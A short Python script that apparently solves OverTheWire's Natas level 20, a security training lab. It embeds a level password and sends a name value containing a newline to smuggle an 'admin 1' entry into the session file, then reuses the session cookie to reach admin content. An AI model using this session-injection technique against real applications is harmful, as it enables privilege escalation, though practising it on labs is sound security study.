import requests
from bs4 import BeautifulSoup

def fetch(params, cookies = {}):
    response = requests.get(
        'http://natas20.natas.labs.overthewire.org/',
        auth=('natas20', 'p5mCvP7GS2K6Bmt3gqhM2Fc1A5T8MVyw'),
        params=params,
        cookies=cookies
    )
    return response

new_name = 'thisismyname\nadmin 1'
response = fetch({ 'name': new_name })
phpsessid = response.cookies['PHPSESSID']

response = fetch({ }, { 'PHPSESSID': phpsessid})
print(response.content.decode())
